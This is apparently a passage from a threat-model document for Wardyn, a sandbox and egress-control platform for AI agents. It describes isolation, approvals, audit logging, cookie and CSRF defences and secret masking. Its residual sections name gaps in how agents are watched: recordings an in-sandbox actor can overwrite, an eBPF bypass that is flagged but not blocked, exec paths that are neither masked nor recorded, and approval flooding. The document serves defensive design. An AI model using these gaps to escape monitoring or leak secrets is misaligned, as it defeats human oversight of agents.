| Insider exceeding own access via agent | Minted credentials are scoped to the task, not the human's full access; the agent never inherits developer credentials. | B5, ID |
| | PARTIAL: that ceiling is set by policy/site-config, and rewriting either is an OPERATOR act — policy CRUD and `PUT /site-config` sit behind `requireOperator`, so with `WARDYN_OIDC_OPERATOR_EMAILS` set a signed-in viewer cannot raise their own ceiling. | |
| | Above that line nothing separates duties — residual #14. | |
| Member escalating past a capability grant | **[v0.6 shipped]** Capability grants bound a member; every switch ships OFF: [detail](#member-escalating-past-a-capability-grant). | B5, ID, AU |
| Member mounting a host directory the operator never allowed | **[v0.6 shipped]** A member-owned workspace is the ONLY path on which a non-operator supplies a host bind source, gated additively: operator deny-list, then a canonicalized real path inside an operator/MDM-set root, then a credential-dotfile deny-list. | B1, ID |
| | Unset roots = no member host mounts at all. Mechanism: [§4.4](#44-member-authored-host-mounts-v06--the-gate). Residuals #25, #26 | |
| Org-held credential reaching a developer-rooted runner host | **[0.9]** Local placement is derived from a classified dispatch plan, and an org-held class is refused unless an admin chose `via_org` or, since 0.9.3, `runner_resident` for the runner's trust class: [B12](#b12--runner-host-vs-the-organisation), residuals #72, #75, #76, #90. | B12, ID |
| A run on an organisation runner reaching runnerd, the API server or in-cluster services | **[0.9.3]** Agent egress only to its proxy, runnerd ingress only from proxy pods, a proxy hard deny on in-cluster names and addresses (extend it with `egress.hardDenyCIDRs`, empty by default), and boot only on an enforced NetworkPolicy canary: [B13](#b13--organisation-runner-vs-its-kubernetes-cluster), residual #89. | B13, L0 |
| Audit tampering by in-sandbox actor | Append-only log, ground-truth stream and tamper-evident PTY casts: [detail](#audit-tampering-by-in-sandbox-actor). | AU |
| Audit rewriting by a DATABASE-level actor (past the append-only triggers) | **[v0.6 shipped]** Migration `0047_audit_hash_chain.sql` makes ONE such rewrite detectable: every post-migration row carries a `row_hash` computed **inside Postgres** in a `BEFORE INSERT` trigger, so the writer cannot choose it. **Tamper-EVIDENCE, not tamper-proofness** — a re-chained tail verifies clean unless a signed checkpoint, kept off-box, covers it ([0.10 signed checkpoints](#45-the-audit-hash-chain--what-it-is-and-is-not)). Detail: [Section 4.5](#45-the-audit-hash-chain--what-it-is-and-is-not) | AU |
| Stored credential moved or forged by a DATABASE writer | **[v0.7.12 shipped]** Envelope v1 binds every secret to its owner and name: [detail](#stored-credential-moved-or-forged-by-a-database-writer). | Swapping a credential between people or names (F1); forging a credential from the public recipient (F2). NOT a restored old row — residual 48 |
| Delegation-chain-splicing on nested `act` claims (IETF March 2026) | Chain integrity-protected end-to-end. Flagged as active research; we defend and monitor, not declare solved. | ID, B5 |
| Inter-tenant lateral movement | Docker: a separate per-run L0 network per sandbox (no shared bridge, no cross-run route) + per-run identity scoping **[shipped]**. Kubernetes: default-deny east-west NetworkPolicy **[shipped]** (empty-ingress + own-proxy-only egress per sandbox pod, [`internal/runner/k8s/sandbox.go`](../internal/runner/k8s/sandbox.go)). | B1, L0 (L1), ID |
| Fleet-policy disablement before malicious action | Policy changes are themselves audited — policy CRUD emits `policy.create/update/delete` **[shipped]**. Fail-closed narrow-only managed settings (`disableBypassPermissionsMode`) 🟢 **[shipped]** for hold runs (`internal/agentpolicy`). | AU |
| Slowloris / connection exhaustion against the SSH pre-auth listener | **[v0.5+ shipped]** Per-connection handshake deadline (cleared once authenticated — never bounds a live session), `MaxAuthTries`, and bounded concurrent counts: 64 connections handshaking by default (`WARDYN_SSH_MAX_HANDSHAKES`; one over it is closed before any handshake byte), at most 16 of them from one source address (`WARDYN_SSH_MAX_HANDSHAKES_PER_SOURCE`), and, counted apart, 256 authenticated connections by default (`WARDYN_SSH_MAX_CONNECTIONS`). Every refusal counts in `wardyn_ssh_connections_refused_total{bound}` and writes a throttled warning. **Residual:** behind a shared ingress or NAT every client shares one source address, and enough sources together can still fill the shared handshake bound until their deadlines. | B9 |
| | `ssh.NewServerConn` otherwise blocks forever with no library-default timeout. | |
| | A SEPARATE bound covers what a `net.Conn` deadline cannot: `sshAuth` wraps its own work in a `sshAuthTimeout` (5s) context, so a `PublicKeyCallback` stuck on a store call or audit write cannot park a slot indefinitely. | |
| | These bounds are load-bearing rather than belt-and-braces: the DAEMON default is off (`WARDYN_SSH_LISTEN` unset), but the one-line installer and the desktop envelope both ship it ON at `:2222` (see B9). | |
| | So the listener exists on those deployments and only the loopback host-port publish keeps it off the network. | |
| Impersonation / unregistered-key access to the SSH gateway | **[v0.5+ shipped]** The TCP listener stays public-key only (no password or keyboard-interactive method); a second door, `GET /runs/{id}/ssh`, accepts the `none` method only on a per-connection configuration built after a redeemed single-use ticket, and only when the operator turns on `WARDYN_SSH_TICKETS`; the trust root is a fingerprint a human registers against their OWN principal (`POST /api/v1/me/ssh-keys`, self-service, no admin-on-behalf-of). | B9, AU |
| | Authorization is owner-or-admin (`run.created_by == the key's principal`, OR the key's `role` column — migration `0043`, re-stamped bounded-stale on every OIDC login (`0046`, `WARDYN_SSH_ROLE_TTL`), never read live, residual #15). A member's key never satisfies the override. | |
| | Every success and a bounded share of refusals are audited under `ssh.authenticate` with the source IP and, where a registered key was involved, the actual principal rather than "unknown"; refusals that name a registered key are recorded at a per-key bounded rate (burst 5, 1/s; per-key buckets are capped at 1024 live keys, and a key past the cap shares the `auth.fail` bound), and refusals with no attributable actor (unknown key, bad username, unknown run) share the `auth.fail` rate bound (burst 5, 1/s), with drops counted in `wardyn_auth_failed_suppressed_total`. Bounds: [`docs/SSH.md`](../docs/SSH.md). | |
| SSH session resource exhaustion against one run | **[v0.5+ shipped]** A per-run cap on concurrent SSH channels, which `session` (shell/exec/sftp) and `direct-tcpip` (`-L`) share, independent of the connection-level cap. Since 0.9 `WARDYN_SSH_MAX_SESSIONS_PER_RUN` sets it; sync has its own cap. | B9 |
| Unrecovered panic in a per-channel SSH goroutine crashing the daemon (and its kill switch) | **[v0.5+ shipped]** Every per-connection AND per-channel goroutine runs through one shared `sshGo` wrapper with `recover()` — a bug in one session never reaches the process. | B1, B9 |
| | Distinct from a nil-Runner panic: `sshFreshRun` (every bridge's first call) refuses closed with a clean channel error when no Runner is configured (`-runner none`, a supported headless mode). | |
| SSH `-L` forwarding reaching past the sandbox | **[v0.5+ shipped]** The destination is validated as the sandbox's OWN loopback (`127.0.0.1`/`::1`/`localhost`) before any exec runs — refused otherwise, with a reason. | B1, B9 |
| | And the sandbox has no OTHER route to forward to regardless (L0, invariant 3; the primitive is `socat` inside the existing netns). | |
| | `-R` and agent/X11 forwarding are refused outright: the gateway serves no global requests (so `tcpip-forward` gets "request denied by peer") and never accepts either channel type. | |
| Sandbox-authored page reading the console session (UI-sandbox relay) | **[v0.6 shipped]** A separate origin, cookie and header stripping, with a stated residual: [detail](#sandbox-authored-page-reading-the-console-session-ui-sandbox-relay). | B10, B1 |
| Unauthenticated / cross-run access to a relayed UI app | **[v0.6 shipped]** One attach-ticket mechanism and a per-app cookie bounded by a session TTL: [detail](#unauthenticated--cross-run-access-to-a-relayed-ui-app). | B10, AU |
| Relay reaching a port the operator never declared | **[v0.6 shipped]** Only ports in the policy's `ui_apps` — operator-authored, at most 8, validated wherever a policy enters (stored, inline, `WARDYN_DEFAULT_POLICY`). | B1, B10 |
| | The port is captured from the effective policy AT TICKET REDEMPTION into the signed cookie, so no later request can name a different one, and the dial target is re-verified per connection. | |
| | Policy names an app, never a command string: what starts is the image's own `/usr/local/bin/wardyn-ui-<name>` launcher. `ssh -L` remains the undeclared-port escape hatch, bounded by its own owner-or-admin gate. | |
| Exec/resource exhaustion through relay connections | **[v0.6 shipped]** Each relay connection is one live `socat` exec, bounded per-run at 8 concurrent (`maxUIConnsPerRun`, vs `WARDYN_SSH_MAX_SESSIONS_PER_RUN` (default 8)), pooled idle connections closed after 90s. | B10, B1 |
| | That bounds connections, NOT the execs behind them: neither substrate offers "kill this exec", so a `socat` whose app-side half is still held lingers until the sandbox stops. | |
| | Published, not hidden — [`docs/UI-SANDBOXES.md`](../docs/UI-SANDBOXES.md) "Resource bounds", `uiIdleConnTimeout`'s own comment ([`internal/api/uigateway.go`](../internal/api/uigateway.go)), and [`scripts/run-e2e-ui-sandbox.sh`](../scripts/run-e2e-ui-sandbox.sh), which asserts what this promises (20 relayed requests must not become 20 execs). A run reload per connection means a stopped run stops serving (409). | |
| Cross-site forged request against a signed-in console session (CSRF) | **[v0.7.3 shipped — in EVERY mode]** Cookie-authenticated writes must be same-origin: [detail](#cross-site-forged-request-against-a-signed-in-console-session-csrf). | ID, B10-adjacent |

### L1 default-deny

- Kubernetes: per-run NetworkPolicy default-deny (agent egress only to its own proxy; metadata
  `169.254.169.254` and Azure's WireServer `168.63.129.16` excluded); the boot canary proves an empty-egress deny-all on one node, not these rule shapes.
- A non-enforcing CNI refuses boot **unless the operator sets `WARDYN_K8S_ALLOW_UNENFORCED_NETPOL=1`
  or `WARDYN_K8S_ACK_AMBIENT_DEFAULT_DENY=1`; both are disclosed in
  [§5's "Operator overrides that boot past a fail-closed gate"](#operator-overrides-that-boot-past-a-fail-closed-gate)**.
- Docker: nftables default-deny **[planned]** (L0 stands in structurally).
- Cilium toFQDNs **[planned]**

### L2 wardyn-proxy

- Domain allowlist (exact + `*.` wildcard);
- method rules;
- first-use approval (`always_deny` / `deny_with_review` / `wait_for_review`, which holds the
  connection for a live operator decision);
- proxy-side credential injection;
- and an unconditional loopback/link-local/multicast/private-reserved/metadata/NAT64-embedded-v4
  guard `allow_all_egress` does not reach — [§4.2](#42-the-unconditional-ip-guard-and-its-two-admin-authored-exceptions)
  for the guard and its two admin-authored exceptions

By default an agent starts before its proxy confirms the policy it loaded. With `WARDYN_START_AFTER_READBACK=on`, a run's first start runs no agent task, attach or `wardyn run exec` before that confirmation, on any substrate, and a start that does not confirm fails the run. The sandbox's own startup (CA install, interactive workspace preparation) and the console's file and resource reads still run first. A revive, restart or live egress edit is not held: its new proxy keeps the 60-second window while the agent runs.

### Sandbox writing into the control plane through the brokered approvals route

- `POST /wardyn/v1/approvals` is dispatched by the proxy on EVERY run, not only `tool_approvals=hold`
  runs, so it is an INBOUND write surface from inside B1:
  - a sandbox can persist a `tool_call` approval carrying agent-supplied `tool`, `cmd` and env-var
    NAMES.
- Bounded structurally rather than by trust:
  - the sandbox presents no credential of its own (`forwardToControlPlane` injects the run token on
    the control-plane leg only, so the row it raises can only be this run's),
  - the route accepts kind `tool_call` and nothing else,
  - an approval naming neither a tool nor a command is refused rather than persisted as an
    undecidable card,
  - and every field is capped for the human who reads it (512 KiB body, 32 KiB `cmd`, 128 B tool
    name, 32 env NAMES — values never cross); a call longer than that is refused, never shown in part.
- What is NOT bounded is VOLUME: nothing rate-limits how many approvals one run may raise, so
  approval flooding/fatigue (AGENT-THREAT-MODEL row 13) is the live attack here.
- And the operator's lever is `tool_rules` — a `deny` answers proxy-side without waking anyone.

### Member escalating past a capability grant

- **[v0.6 shipped; two kinds added in v0.7, one in v0.7.2, three in v0.8, one in 0.8.9]**
- Capability grants (`capability_grants`, migration `0042`) bound what a MEMBER chose on the ten
  closed kinds `capabilityKinds` names, resolved deny-before-allow-before-switch by one resolver
  (`capAllowed`/`capGranted`).
- **EVERY switch ships OFF** — fail-open by design, residual #20 — and a capability never narrows
  what the ADMIN pre-authorized.
- Mechanism: [§4.3](#43-capability-grants-v06--the-mechanism)

### Audit tampering by in-sandbox actor

- Append-only Postgres log (UPDATE/DELETE trigger raises exception) **[shipped]**;
- tamper-proof eBPF/Tetragon ground-truth stream **[shipped]** (host sensor +
  `wardyn-tetragon-ingest` → `kernel.*` via `POST /api/v1/internal/groundtruth`), correlated on
  `run_id`, exported through the audit sinks.
- PTY replay is tamper-EVIDENT, not tamper-proof:
  - the upload route accepts a run-token-authenticated PUT for the run's whole lifetime and upserts
    on conflict, so an in-sandbox actor can overwrite its own cast before the run ends.
  - But every upload emits its own `recording.upload` row, so the overwrite is visible even though
    the replaced bytes are not recoverable.
  - A plain log (an image without asciinema) replaces its own earlier upload each time it goes up,
    so there `replaced` alone does not show tampering.
- A long run's cast arrives in parts (wardyn-rec's tail upload, `/recordings/{run}/parts/{n}`), each
  capped at 64 MiB and audited as its own `recording.upload` row,
  - so the same route can also add parts, up to `types.RecordingMaxParts`
  - (2048: no run-lifetime or disk limit bounds an honest run's part count, so it is a named ceiling
    above five and a half years of 24 h parts or 64 GiB of output).
- Past it the proxy and the control plane refuse the part (413, audited `reason: part_limit`),
  - so a run's stored recording is bounded at 2048 uploads of at most 64 MiB, and a replay or list
    render at 2048 reads.
- Each part is masked with the secrets registered when it arrives, so a value printed before it is
  registered stays in an earlier part.
- A revoked run token still reaches its own run's decision door inside the five-minute grace after
  each end of the run, and after a later server write to the ended run's row, until it expires
  (about an hour), even after a kill for compromise. A holder can add egress, content-scan, DNS
  and model token-count rows to that run only, set its failure hint to a Bedrock one (a fixed
  sentence naming at most an HTTP status and an error class) or clear such a hint, and write at
  most one refusal (`authz.denied`) row on it in each 65 minutes from each server process. A
  holder of the run's revoked or expired token can also write at most one `run.report.drop` row on
  it in each 65 minutes from each server process: with a revoked token only by a malformed report
  inside that grace, or while the run, or its runner's pending actions, cannot be read, and with
  an expired one only until about two hours after the run is over.
- Detection-only (the `ld-linux`/`mmap` bypass is flagged, never blocked);
- honestly degradable (`/healthz` reports `ebpf_groundtruth=unavailable`);
- host eBPF is blind inside CC3/Kata (`kernel.sensor.bypass`).

### Stored credential moved or forged by a DATABASE writer

- **[v0.7.12 shipped]** Every `secrets` row is envelope v1 (`0069_secret_envelope_v1.sql`,
  `internal/secretstore/pg`):
  - a fresh 32-byte data key per save seals the value with AES-256-GCM, bound as associated data to
    the row's own `(owned_by, name)`,
  - and the data key is wrapped by a key-encryption key bound to the same pair and its `kek_id`
    (`internal/secretstore/kek`).
- A ciphertext moved to another person, another name, or into the operator's slot fails that
  check.
- The `local` KEK is derived from `WARDYN_AGE_KEY` with HKDF-SHA256 and is symmetric, so the public
  age recipient no longer lets anyone write a row that opens.
- A key service holds the KEK instead under `WARDYN_KEK=transit` (Transit binds `associated_data`
  server-side), `WARDYN_KEK=awskms` (the wrap's encryption context carries the row's bind) or `WARDYN_KEK=azurekv`:
  - there the RSA wrap alone binds nothing and anyone with the public key could make one,
  - so every wrap also carries a Key Vault ES256 signature over the row's bind, both key versions
    and the ciphertext, which `azurekv.KEK` verifies before any `unwrapkey`.
- Every refusal names the row, never the value, and is never read as "not found" — so
  `loadOrCreateSecret` fails boot rather than minting a fresh signing key over a tampered one.
- Pre-envelope rows are converted once at boot and never read again.
- After that, an older wardynd still running is refused by name ("an older wardynd is still
  writing"):
  - a new name it inserts lands as v0 and the next boot converts it;
  - a name it replaces keeps its v1 columns around an age payload and must be set again

### Sandbox-authored page reading the console session (UI-sandbox relay)

- **[v0.6 shipped]** The relayed app is code from inside B1 running in the operator's browser,
  treated as hostile page content:
  - served on a SEPARATE ORIGIN, with boot REFUSING a listen address equal to `-listen`
    (`validateUISandboxConfig`, `cmd/wardynd`).
- Cookies are not port-scoped, so a shared *hostname* would still leak:
  - every forwarded request has ALL `wardyn_*` cookies (their `__Host-`/`__Secure-` spellings
    included) plus `Authorization`/`Proxy-Authorization` and any `?ticket` STRIPPED,
  - and every response has `Set-Cookie: wardyn_*` DROPPED (a sandbox-set `wardyn_ui_sess` would be
    an authentication attack, not a rendering quirk)
  - — both pinned by [`internal/api/uigateway_test.go`](../internal/api/uigateway_test.go).
- Every `Set-Cookie` carrying a `Domain` attribute, or with no name, is also DROPPED — on a `1xx`
  (Early Hints) as well as the final response —
  - so the app's SERVER cannot plant a cookie on sibling hosts under a shared parent domain, nor
    smuggle a nameless one whose value the browser sends back as `wardyn_ui_sess`.
- Every `Clear-Site-Data` header is DROPPED, on a `1xx` and on the final response: the browser
  applies it to the whole registrable domain, so the app's server leaves the browser state of the
  console, other relay sessions and sibling sites alone — pinned by
  [`internal/api/uigateway_cookies_test.go`](../internal/api/uigateway_cookies_test.go).
- Inbound, `WARDYN_UI_SANDBOX_STRIP_COOKIES` (`allow:`/`deny:` cookie names, unset = every
  non-`wardyn_*` cookie forwarded; `allow:__Host-*` is the browser-guaranteed host-only choice)
  keeps a sibling host's **HttpOnly** `Domain=` cookies away from the app
  - — pinned by
    [`internal/api/uigateway_cookies_test.go`](../internal/api/uigateway_cookies_test.go) in both
    gateway modes.
- **Residual:** both controls are header-only; the relayed page's own `document.cookie` can still set
  a `Domain=<parent>` cookie and read non-HttpOnly sibling cookies.
- The bound is the relay host's registrable domain, which since #1241 is also the console's (the
  enter binding needs one site): keep nothing else whose non-HttpOnly cookies matter on it.
- Under TLS the console's own cookies are `__Host-` cookies, which a planted `Domain=` cookie cannot
  override — see residual 18 for what that leaves open (#1258).
- `Referrer-Policy: no-referrer` keeps the enter URL's ticket out of outbound links; `X-Forwarded-*`
  is removed (names are compared ignoring punctuation and case, so `X_Forwarded_For` goes too) and not re-added, except `X-Forwarded-Prefix`, which the relay sets from the session to the app's own prefix (no hostname, address or principal) and which nothing in Wardyn reads back.
- `Service-Worker-Allowed` is removed from every relayed response and set to the app's own
  `/r/<run-id>/<app>/` on the worker-script fetch (`uiConfineServiceWorker`),
  - so a relayed service worker never controls more than its own app — pinned by
    `TestUIGateway_RelayConfinesServiceWorkerScope`.
- The console never iframes a relayed app.

### Unauthenticated / cross-run access to a relayed UI app

- **[v0.6; inbound rc.8]** Three ways in, never falling through to the console session cookie or
  admin bearer:
  - for a declared app, a single-use, 30s, owner-or-admin attach ticket (the SAME
    `POST /runs/{id}/attach/ticket` the browser terminal mints) redeemed at `/__wardyn/enter`;
  - for an `inbound` app, a single-use ticket for the run's owner or a named caller
    (`handleAppTicket` in [`internal/api/inbound_ticket.go`](../internal/api/inbound_ticket.go));
  - or that caller's inbound token as `Authorization: Bearer wdn_…`, the only bearer the gateway
    takes, stripped before the sandbox ([`internal/api/uigateway_inbound.go`](../internal/api/uigateway_inbound.go)).
  - That inbound token can also come from [inbound federation](../docs/operations/inbound-federation.md): an organization's own provider token swapped for a service identity's inbound token, of the same kind and checked the same way.
  - No role reaches an inbound app (residual #98).
  - The attach ticket RE-CHECKS against fresh state what it cannot prove:
    - owner-or-admin for THIS run,
    - run still `RUNNING` with a sandbox,
    - app declared in the run's EFFECTIVE policy (from the `run.policy.resolve` envelope, never
      `policy_id`, so an inline-policy run cannot inherit the default policy's apps).
- Only then is an HMAC-signed cookie issued: `HttpOnly`, `SameSite=Lax`, `Path=/r/<run-id>/<app>/`
  - — scoped to the ONE app its ticket named, so a run's several declared `ui_apps` hold a session
    each instead of the newest replacing the rest.
- Every cookie failure answers one indistinguishable 403: no fallback, no oracle.
- The cookie carries its own issued-at, bounded by `WARDYN_UI_SANDBOX_SESSION_TTL`,
  - and owner-or-admin is re-asserted against the freshly-loaded run — plus the session revoke
    cutoff — on every NEW connection and at least every 30s on a reused (pooled) one,
  - each refusal audited as `ui.authorize`/`denied` with its reason;
  - an off-boarded or revoked human therefore loses the app within 30s.
- A role demotion and a revoke naming the human's email are NOT caught (the cookie's role is a
  login-time snapshot and the relay principal is the OIDC `sub`);
  - `WARDYN_UI_SANDBOX_SESSION_TTL` — or `all: true` — is the bound on those.
- Every enter is audited (`ui.authorize`).

### Cross-site forged request against a signed-in console session (CSRF)

- **[v0.7.3 shipped — in EVERY mode, which is the change]** A session cookie is AMBIENT authority:
  - a page on any origin can cause a `POST` the browser then authenticates as the signed-in human.
- Every COOKIE-authenticated mutating request is now refused unless it is same-origin
  - — `sameOriginOrRefuse` ([`internal/api/csrf.go`](../internal/api/csrf.go)), called at the top
    of the OIDC session branch of `humanOrAdminAuth`
    ([`internal/api/http.go`](../internal/api/http.go)), before any handler or published context.
- The browser's own `Sec-Fetch-Site` label (page script cannot write it) refuses outright whenever
  it is PRESENT and is neither `same-origin` nor `none`
  - — `same-site` included, which is precisely the sibling host on a shared parent domain
    `SameSite=Lax` does not bind, and which a browser may send with no `Origin` at all;
- a PRESENT `Origin` must name `r.Host` or the host of `WARDYN_OIDC_REDIRECT_URL`
  - — the second name is what a TLS-terminating ingress needs, and is why the SCHEME is
    deliberately not compared;
- a malformed, opaque (`null`) or host-less `Origin` fails CLOSED.
- **What this closes:** through 0.7.2 the check lived in the LOCAL-MODE arm alone
  (`isLoopbackOrigin`) and an SSO deployment leaned on the cookie's `SameSite=Lax` alone
  - — a browser rule, not ours, that does not bind a same-SITE sibling on a shared parent domain.
- The local arm now compares that same PARSE against its own `r.Host` (it has no second name to
  accept) and shares the Fetch-Metadata refusal and the refusal sentence,
  - so the two modes cannot drift ([`internal/api/csrf_test.go`](../internal/api/csrf_test.go)
    tables both).
- **Every refusal is audited** on the existing `auth.fail` action with `reason`
  `cross_origin_refused` (rate-bound and coalesced like every other refusal in this middleware),
  - so "is someone attacking this" and "why did the console stop saving" are both answerable from
    the trail.
- **Three bounds, stated:**
  - a request carrying NEITHER header passes — that is a CLI/API client, which holds no ambient
    cookie to forge;
  - the BEARER lane is exempt BY CONSTRUCTION (a token is not something a browser attaches for an
    attacker), so no CLI/CI access changes;
  - and in LOCALMODE a PRESENT `Origin` must now name THIS listener — host **and port** —
    - so a page at `http://localhost:<port>` posting to `http://127.0.0.1:<port>`, or one another
      process serves at `http://127.0.0.1:<other-port>`, is REFUSED.
- 0.7.2 accepted any loopback `Origin`, which made every mutating route of a LocalMode daemon
  drivable, unauthenticated, by any other page on the machine's loopback:
  - ports are not part of a SITE, so `Sec-Fetch-Site` labels that request `same-site`, not
    `cross-site`,
  - and no handler reads `Content-Type`, so the `POST` is a simple request needing no preflight.
- The console's own fetches are same-origin relative URLs, so nothing the product serves is
  affected.
- A credential sign-in starts with a `GET`, which this guard passes. The four starts (Azure DevOps, Azure Foundry,
  Azure CLI, a model provider's own sign-in) read the same label and ask the person to continue when another site
  opened them (`askForeignSignInStart`).
- The per-run UI-gateway cookie (`wardyn_ui_sess`, B10) is a different credential on a different
  origin and is NOT covered by this guard.
- The PTY-attach WebSocket is covered by its OWN same-origin check (`attachOriginRefused`,
  [`internal/api/csrf.go`](../internal/api/csrf.go), decided before `websocket.Accept`),
  - which 0.7.3 widens with the SAME second host so browser attach works behind that ingress
  - — made as an explicit host comparison rather than through
    `websocket.AcceptOptions.OriginPatterns`, which are `path.Match` GLOBS and so could not express
    an IPv6-literal ingress host as a literal.

### 4.1 Output masking, and the paths it does not cover

- SecretRegistry masking (`<secret-hidden>`, `internal/secretmask`) covers the default brokered recording-upload path, audit events and proxy decision logs **[shipped]**.
- It is **verbatim-match only**.
- On the upload path the body is asciicast JSON, so each secret's JSON-escaped rendering is masked alongside its raw bytes (`JSONEscapedVariants`), covering quote/backslash-bearing values. A delivered `file_secret` or `env_secret` value with a line break inside it is also registered with CR LF line ends, which a terminal prints, and as each line of at least `MinLen` bytes (`fileSecretRenderings`, `envSecretRenderings`).
- A secret SPLIT across two output events by the recorder's PTY read boundaries stays a residual the verbatim match cannot close, since the `"],[t,"o","` framing interrupts the byte run.
- The live-attach path masks raw PTY bytes and is unaffected.
- **Verbatim-match means per-RENDERING, not per-credential**, and that is the reading that bites.
  - Registering `Bearer sk-…` does not mask a bare `sk-…` in the same buffer, and registering a token does not mask the base64 an `Authorization: Basic` header carries it in.
  - Adding every rendering is the REGISTERING side's job.
  - Proxy-side (`internal/egress/proxy`, the registry `Proxy.httpError` and the decision log consult) all four sites now do it through one definition.
    - `registerHeaderCredentialFor` / `registerBasicAuthCredential` (`inject.go`) and `upstreamProxy.maskValues` (`upstream.go`) — covering the formatted header value, the bare credential under a scheme prefix, and the decoded `user:pass` and password half behind a Basic rendering.
  - An AI gateway route always scrubs its response: [AI gateway run identity](#ai-gateway-run-identity-opt-in).
  - Not covered, and underivable from what the proxy holds: a `Format` that glues the secret to a suffix rather than a space-separated prefix, and hex-encoded or model-narrated forms, which no verbatim matcher catches.

**Recording and masking boundaries.**

- **Screen recordings are never masked.** At recording level `screen_actions` a relayed desktop (noVNC, Linux VM or macOS VM) is kept as the frames it drew (`recordDesktopConn` and `recordVMDisplay` in [`internal/api/uigateway_record.go`](../internal/api/uigateway_record.go)). A secret the screen shows is in the recording.
- The optional `WARDYN_RECORDING_MOUNT`/`-out-dir` single-host recording fallback bypasses the control plane and delivers UNMASKED casts (masking is structurally control-plane-side — `wardyn-rec` holds no secret values).
  - Do not use it where recordings are viewer-exposed.
  - Its `.cast` and `.log` delivery now goes through `FSStore.SaveRecordingFile`, sharing the durable erasure fence with API and attach writers.
  - A `recordings`-scope erase serializes the fence and deletion against each writer's final fence check and commit (`PGStore.runTx`, `FSStore.saveFile`); incoming streams are staged privately outside that lock.
  - The fallback copies the prepared file under the lock, retaining its existing in-place overwrite, file-write authorization, ownership and permissions.
  - Normal `SaveCast` commits still use an atomic rename.
  - All suffix parts share the run lock.
  - New opens and stat calls check the fence even if a raw file or row was recreated; a reader already opened before the erase may retain bytes.
  - Filesystem markers are synced before success and never retention-swept, nor are the persistent per-run `.lock` files.
  - Local Unix advisory-lock support is required, and a failed directory sync refuses the operation, except where the filesystem cannot sync one (FUSE, 9p).
  - This covers cooperative Store/recorder writers on metadata whose integrity is protected.
  - Postgres tombstones likewise survive retention.
  - A shared-volume actor able to remove metadata can defeat that filesystem fence: this fallback is not a boundary against a writer controlling the recording root.
  - Erasure does not reach sandbox-local capture files, independent exports or a restored pre-erasure backup.
  - A later new run ID remains usable.
- **Recording-derived task output is another retained copy.**
  - The available numbered asciicast parts are decoded, output payloads concatenated before streaming masking, and only a bounded masked tail is committed.
  - It retains `recordingReader`'s owner-or-operator gate, including recovery gaps and stored rows after a backend change.
  - Recorder delivery lacks a verified end marker, so every result remains incomplete.
  - Missing masking coverage refuses source reads; lost coverage drops the result, and the final commit locks and rechecks the manifest.
  - The recordings-erasure adapter installs a separate durable output fence before `DeleteRun`, including when no recording backend is currently configured.
  - The conditional output commit checks that fence under the output lock, preventing already-open recording bytes from being retained again.
  - It preserves independently captured stdout and pane snapshots.
  - Erasure and retention never remove source tombstones.
  - The recording commit and output-work commit are not atomic across stores: an interrupted, unacknowledged upload may require an authorized, cooldown-limited missing/gap read to repair its output.
  - Acknowledged eligible uploads durably queue recovery, but do not guarantee it finishes.
  - An upload acknowledged while the runner's capabilities could not be read queues none: terminal finalization, or the same authorized read, recovers it.
  - Decoded output is masked in bounded batches with fresh registry reads before tail truncation.
  - Each source read and each leader pass has a ten-second budget: a sufficiently large valid joined cast can time out on every retry, which restarts from the beginning.
  - A timeout leaves pending work and preserves an earlier final row.
  - Claim cooldown and oldest-claim ordering let other runs proceed, but sustained backlog can outlive `api.RunSecretGrace` and lose the masking manifest required for recovery.
  - Missing coverage refuses further reads; output retention is checked against the current database clock at the final conditional write after blocking locks, and expired work is retired without recreating output.
  - This is bounded best-effort recovery, not a completeness or delivery-latency guarantee.
- **The registry is shared through Postgres and fails closed; four things stay outside it.**
  - `secretmask.Registry` holds every value a run was given, and each replica's in-memory copy is a cache of what is committed.
  - That is wardynd's registry. The egress proxy's own registry, which masks its decision log and its error bodies, has no Postgres backend and is process-local (`Registry` in [`internal/secretmask/secretmask.go`](../internal/secretmask/secretmask.go)).
  - Dispatch commits a sealed per-run masking manifest (the exact bytes of every rendering the run received) before the sandbox starts.
  - Values registered later, and the per-owner sign-in tokens, are committed to `mask_values` before the call that hands them out returns.
  - Both are sealed under the run owner's key, so destroying that key leaves them undecryptable.
  - Every replica masks with that corpus, whichever replica served the request and across restarts.
  - The five doors that relay or persist sandbox output (the recording upload, live attach, exec relay, SSH shell and live output read) answer `503` `mask_state_unavailable` (the SSH shell refuses with a channel error and the same `authz.denied` row) for a run whose manifest they cannot prove complete.
    - And a consumer that cannot prove its copy current replaces a live chunk with the placeholder, answers an upload `503` and refuses an attach.
    - A recording upload proves its copy current again after each batch of its body arrives, up to 1 MiB with a shared corpus, and masks the batch with the corpus it then holds.
    - So a value handed to the run while the upload waited or was being read is masked, in the bytes the upload still held back as well.
    - A batch it cannot vouch for, or a corpus whose run is not covered when it is adopted (an erasure mid-upload), ends the upload `503`, and the store keeps none of it.
  - A `mask_copies` erase also records a durable owner fence, including when no values exist.
  - Global registration compares that fence with a cursor snapshot taken before credential reads or network exchange: a delayed AWS or Entra response cannot register behind the erase.
  - A new sign-in can use a later snapshot.
  - Fences survive row retention and process restarts.
  - Erasure reaches another replica's cached globals at its next fresh read; ordered cache reads do not reapply old work after that read.
  - A full registry reload keeps any value committed at a generation above its snapshot, and the next read applies it, so a reload never unmasks a value committed after the snapshot.
  - Global registration also requires its rows to have been applied and its values to remain available for masking: a healthy corpus read that skipped an unreadable row cannot authorize credential use.
  - Cached retired values still mask through their existing grace.
  - Already-held bytes and previously returned maskers are not revoked, and restoring a pre-erasure backup restores that backup's fence state too.
  - This is what makes several replicas (`ha.enabled`) a supported topology; the Helm chart and the daemon each refuse a second replica without it.
  - Residuals:
    - **Runs that predate 0.8.6 have no manifest**, so after any restart they are refused at those doors rather than masked, until they end.
    - **SSH exec, SFTP and direct-tcpip were never masked** (`sshgateway_channels.go`), and masking is verbatim only.
    - **REST exec (`POST /runs/{id}/exec`, `run_exec.go`) is never masked or recorded either**, and it is on with the SSH gateway off.
      - So a deployment with no SSH listener still gives a run's owner, or their API token, an unmasked command door.
      - Its per-run controls are `deny_interactive`, `deny_task_mode_exec` on a background run, a `data_out` rule other than `allowed` and the run's channel cap. Unlike SSH exec it takes a background-only run, so whoever may enter a background run (its owner or their API token; a super admin on their own or an operator-owned run, who skips the profile's limits there) can run commands in it. Each command and its exit code are audited (`run.command.exec`); its output is neither masked nor recorded. Tool rules and approvals do not see these commands.
    - **Masking depends on Postgres.** With it unreachable, uploads and new attaches are refused and live output shows the placeholder: availability is traded for never persisting a credential.
